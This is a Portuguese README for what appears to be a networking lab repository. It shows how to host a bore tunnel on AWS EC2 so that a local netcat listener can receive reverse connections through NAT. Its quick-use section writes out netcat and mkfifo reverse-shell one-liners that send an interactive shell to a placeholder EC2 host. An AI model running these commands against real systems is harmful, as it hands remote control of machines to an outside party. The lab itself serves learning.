\# NAT e Túneis com bore na EC2



Laboratório de \*\*conexão TCP reversa em ambiente controlado\*\*, contornando NAT com:



\- \*\*bore\*\* hospedado em uma instância \*\*AWS EC2\*\* (servidor próprio)

\- \*\*Port Forwarding\*\* no roteador (alternativa quando há acesso administrativo)



> Conteúdo apenas para fins educacionais e testes em ambientes autorizados.



\## Problema



Quando duas máquinas estão em redes diferentes, conexões de entrada são bloqueadas pelo NAT/roteador. Este repositório documenta uma solução: hospedar o `bore server` em uma EC2 e usar o `bore local` na máquina local para expor a porta do listener.



```text

máquina remota → EC2:<PORTA\_BORE> → bore server → bore client (máquina local) → localhost:<PORTA\_LOCAL>

```



\## Estrutura



\- `docs/` — passo a passo completo do laboratório

\- `scripts/` — scripts de apoio (instalação, servidor, conexão reversa via FIFO)

\- `images/` — evidências do laboratório (use apenas dados fictícios/sanitizados)



\## Requisitos



\- Instância AWS EC2 (Amazon Linux 2023) com IP público (recomendado Elastic IP)

\- Security Group liberando: `22`, `7835`, `1024-65535`

\- Sub-rede pública com rota `0.0.0.0/0` → Internet Gateway

\- `bore` instalado na EC2 e na máquina local

\- `nc` (`nmap-ncat`) na EC2 para testes locais



\## Uso rápido



\### 1. Na EC2

```bash

nohup bore server > bore.log 2>\&1 \&

ss -tlnp | grep 7835

```



\### 2. Na máquina local

```bash

nc -lvnp 4444

bore local 4444 --to <IP\_PUBLICO\_EC2>

```



\### 3. Na máquina remota de teste

```bash

nc <IP\_PUBLICO\_EC2> <PORTA\_BORE> -e /bin/bash



\# ou, se o nc não tiver -e:

rm /tmp/f; mkfifo /tmp/f; cat /tmp/f | /bin/sh -i 2>\&1 | nc <IP\_PUBLICO\_EC2> <PORTA\_BORE> > /tmp/f

```



\## Segurança



\- Não versione arquivos `.pem`, `.key`, `.env`, logs ou prints com dados reais.

\- Use sempre placeholders (`<IP\_PUBLICO\_EC2>`, `<PORTA\_BORE>`, `<PORTA\_LOCAL>`).

\- Mantenha o repositório privado se incluir evidências de laboratório.

